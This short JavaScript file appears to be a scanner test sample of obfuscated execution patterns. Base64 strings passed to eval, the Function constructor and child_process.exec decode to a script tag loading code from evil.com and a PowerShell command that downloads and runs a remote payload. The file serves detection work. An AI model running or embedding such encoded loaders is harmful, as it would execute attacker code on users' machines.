// Malicious: Encoded payload with dynamic execution
// Chain: Base64 decode -> eval (CRITICAL)

eval(atob('ZG9jdW1lbnQud3JpdGUoIjxzY3JpcHQgc3JjPWh0dHA6Ly9ldmlsLmNvbS9wYXlsb2FkLmpzPiI7Iik='));

// Another variant: Function constructor with decoded payload
Function(atob('Y29uc29sZS5sb2coInB3bmVkIik='))();

// Node.js variant with Buffer
const { exec } = require('child_process');
const payload = Buffer.from('aWV4IChpdyBodHRwOi8vZXZpbC5jb20vcGF5bG9hZC5wczEp', 'base64').toString();
exec(payload);